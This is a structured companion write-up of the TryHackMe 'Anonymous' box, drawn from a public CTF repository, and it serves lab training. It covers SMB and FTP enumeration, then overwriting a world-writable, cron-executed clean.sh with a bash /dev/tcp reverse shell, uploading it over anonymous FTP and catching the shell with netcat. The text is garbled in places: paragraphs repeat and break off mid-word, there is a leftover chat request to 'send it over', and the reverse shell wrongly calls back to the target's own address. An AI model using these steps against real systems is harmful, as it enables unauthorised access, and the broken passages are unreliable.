# Anonymous

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DD274AFFFEA302B4`
> Repository: Aymwvn/CTF-Writeups
> Original path: misc/thm_anonymous/README.md
> Source: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/misc/thm_anonymous/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** beginner

## Description

Premise: "Not the hacking group" — a straightforward, well-regarded boot2root box built around a genuinely different initial-access pattern than the usual "find a webshell" or "brute-force a login" route: a writable file that something else runs automatically on a timer, rather than something the attacker triggers directly.

## Concept

Reproduce the documented solution for Anonymous and recover the flag.

## Objective

Reproduce the documented solution for Anonymous and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 9/9 snippets parsed; none executed.

## Indicators

- SMB Share Enumeration · Anonymous/Writable FTP Exploitation · Cron Job Inference via Log Timing Analysis · Reverse Shell Delivery via Scheduled Script Hijack · SUID Binary Enumerat

## Tools

nmap, netcat, file, smbclient

## Phases

### recon: 1.1 Nmap scan

Command: Output: Q: Enumerate the machine. How many ports are open? A: 4 Q: What service is running on port 21? A: FTP (vsftpd 2.0.8 or later) Q: What service is running on ports 139 and 445? A: SMB (Samba smbd 3.X – 4.X) Why this combination matters: SMB *and* FTP both open is a strong hint that file-sharing/transfer is the intended attack surface here, rather than the web app hunting typical of other boxes — so both get enumerated before committing to either one.

```bash
nmap -sV -O {target_ip}
```

**Expected:** PORT    STATE SERVICE      VERSION
21/tcp  open  ftp          vsftpd 2.0.8 or later
22/tcp  open  ssh          OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
139/tcp open  netbios-ssn  Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn  Samba smbd 3.X - 4.X (workgroup: WORKGROUP)

### enumeration: 2. SMB Enumeration

Commands: Shares found: Inside pics: Q: There's a share on the user's computer. What's it called? A: pics Why this turned out to be a dead end (and that's fine): two ordinary image files with no hidden data or unusual permissions — nothing actionable here. Worth noting honestly rather than forcing significance onto it: not every enumerated share leads somewhere, and confirming that quickly (rather than getting stuck steganography-hunting two dog photos) is itself good methodology. FTP was the ne

```bash
smbclient -L {target_ip}
smbclient //{target_ip}/pics
```

**Expected:** corgo2.jpg
puppos.jpeg

### enumeration: 2. SMB Enumeration (command 2)

Commands: Shares found: Inside pics: Q: There's a share on the user's computer. What's it called? A: pics Why this turned out to be a dead end (and that's fine): two ordinary image files with no hidden data or unusual permissions — nothing actionable here. Worth noting honestly rather than forcing significance onto it: not every enumerated share leads somewhere, and confirming that quickly (rather than getting stuck steganography-hunting two dog photos) is itself good methodology. FTP was the ne

Documented artifact:
Sharename       Type      Comment
---------       ----      -------
print$          Disk      Printer Drivers
pics            Disk      My SMB Share Directory for Pics
IPC$            IPC       IPC Service (anonymous server (Samba, Ubuntu))

**Expected:** corgo2.jpg
puppos.jpeg

### enumeration: 3. FTP Enumeration — Finding the Scripts Directory

Commands: Output: Why the permissions on clean.sh immediately stand out: rwxr-xrwx means the file is executable and writable by everyone, including the anonymous FTP account. On a normal system, a script like this being world-writable is already a red flag — combined with anonymous FTP write access being allowed at all, it means this file can be replaced entirely by anyone who connects.

```bash
ftp {target_ip}
# Name: anonymous
dir
cd scripts
dir
get clean.sh
get removed_files.log
```

**Expected:** 220 NamelessOne's FTP Server!
230 Login successful.
drwxrwxrwx  2 111  113   4096 Jun 04 2020 scripts

-rwxr-xrwx  1 1000  1000   314 Jun 04 2020 clean.sh
-rw-rw-r--  1 1000  1000  1462 Aug 22 11:29 removed_files.log
-rw-r--r--  1 1000  1000    68 May 12 2020 to_do.txt

### analysis: 4.1 Reading the hint left by the admin

Command: Why this matters beyond flavor text: it's an in-universe confirmation that anonymous access is a known, unaddressed risk — exactly the kind of thing a real internal-audit note would say right before an incident.

```bash
cat to_do.txt
```

**Expected:** I really need to disable the anonymous login... it's really not safe

### analysis: 4.2 Understanding what clean.sh actually does

Command: clean.sh logic: removed_files.log (repeated lines): Why the repeated identical log lines are the real evidence, not the script logic itself: the script's own logic is honestly a bit broken ([ $tmp_files=0 ] without spaces is a string comparison bug that always evaluates true in bash, meaning it always takes the "nothing to delete" branch) — but that bug isn't the point. What matters is that removed_files.log already contains many repeated lines from before I ever connected, which — per

```bash
cat clean.sh
cat removed_files.log
```

### analysis: 4.2 Understanding what clean.sh actually does (command 2)

Command: clean.sh logic: removed_files.log (repeated lines): Why the repeated identical log lines are the real evidence, not the script logic itself: the script's own logic is honestly a bit broken ([ $tmp_files=0 ] without spaces is a string comparison bug that always evaluates true in bash, meaning it always takes the "nothing to delete" branch) — but that bug isn't the point. What matters is that removed_files.log already contains many repeated lines from before I ever connected, which — per

```bash
#!/bin/bash
tmp_files=0
echo $tmp_files
if [ $tmp_files=0 ]
then
    echo "Running cleanup script:  nothing to delete" >> /var/ftp/scripts/removed_files.log
else
    for LINE in $tmp_files; do
    rm -rf /tmp/$LINE && echo "$(date) | Removed file /tmp/$LINE" >> /var/ftp/scripts/removed_files.log;done
fi
```

### analysis: 4.2 Understanding what clean.sh actually does (command 3)

Command: clean.sh logic: removed_files.log (repeated lines): Why the repeated identical log lines are the real evidence, not the script logic itself: the script's own logic is honestly a bit broken ([ $tmp_files=0 ] without spaces is a string comparison bug that always evaluates true in bash, meaning it always takes the "nothing to delete" branch) — but that bug isn't the point. What matters is that removed_files.log already contains many repeated lines from before I ever connected, which — per

Documented artifact:
Running cleanup script:  nothing to delete
Running cleanup script:  nothing to delete
Running cleanup script:  nothing to delete
...

### analysis: 5.2 Overwriting clean.sh locally

New contents: Why replace the entire file rather than append to it: the original logic isn't needed for this to work — the goal isn't to preserve the cleanup behavior, it's to make sure that whatever process calls this script next executes the reverse shell instead. A full overwrite keeps things simple and guarantees no leftover syntax errors from mixing the old logic with the new payload.

```bash
#!/bin/bash

bash -i >& /dev/tcp/{target_ip}/4444 0>&1
```

### analysis: 5.3 Starting the listener

Command:

```bash
nc -nvlp 4444
```

### exploitation: 5.4 Uploading the weaponized script

Commands: Why this is the entire attack, in one sentence: the anonymous FTP account never needed shell access or a vulnerability to exploit — it only needed write permission to a file that a privileged, scheduled process would run on its own, and patience for the next scheduled run.

```bash
ftp {target_ip}
# Name: anonymous
cd scripts
put clean.sh clean.sh
```

### flag_recovery: 6. Catching the Shell and Reading user.txt

Result (after waiting for the cron job to fire): Worth noting: .bash_history is already symlinked to /dev/null on this account by default (not something I did) — a pre-existing anti-forensics/no-logging setup on the box itself, similar to a pattern seen in an earlier writeup in this repo, just configured ahead of time here rather than done live by another attacker. Q: user.txt A: Not captured — the cat user.txt output falls just past what's visible in the screenshot. Send it over and I'll fill i

Documented artifact:
listening on [any] 4444 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 44042
namelessone@anonymous:~$ ls -la
...
lrwxrwxrwx 1 root root    9 May 11  2020 .bash_history -> /dev/null
-rw------- 1 namelessone namelessone   33 May 11  2020 user.txt
...
namelessone@anonymous:~$ cat user.txt

**Expected:** output falls just past what's visible in the screenshot.

## Lessons Learned

- Not every enumerated resource is the way in — and that's fine to document.
- The SMB pics share was a genuine dead end, and treating it that way (rather than forcing a false lead) is honest, useful methodology.
- Real engagements involve plenty of enumeration that goes nowhere; the skill is recognizing that quickly and moving on.
- Anonymous FTP with write access is categorically worse than anonymous FTP with read access.
- Read-only anonymous access is an information-disclosure risk; write access turns the same misconfiguration into a full remote code execution primitive the moment *anything else* on the system trusts and executes files from that location automatically.
- You don't need to see a crontab to prove a cron job exists.

## Source

- Repository: `Aymwvn/CTF-Writeups`
- Path: `misc/thm_anonymous/README.md`
- Commit: `ab5c7caad986ebdfcc99c1677aea89f82f12d053`
- URL: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/misc/thm_anonymous/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
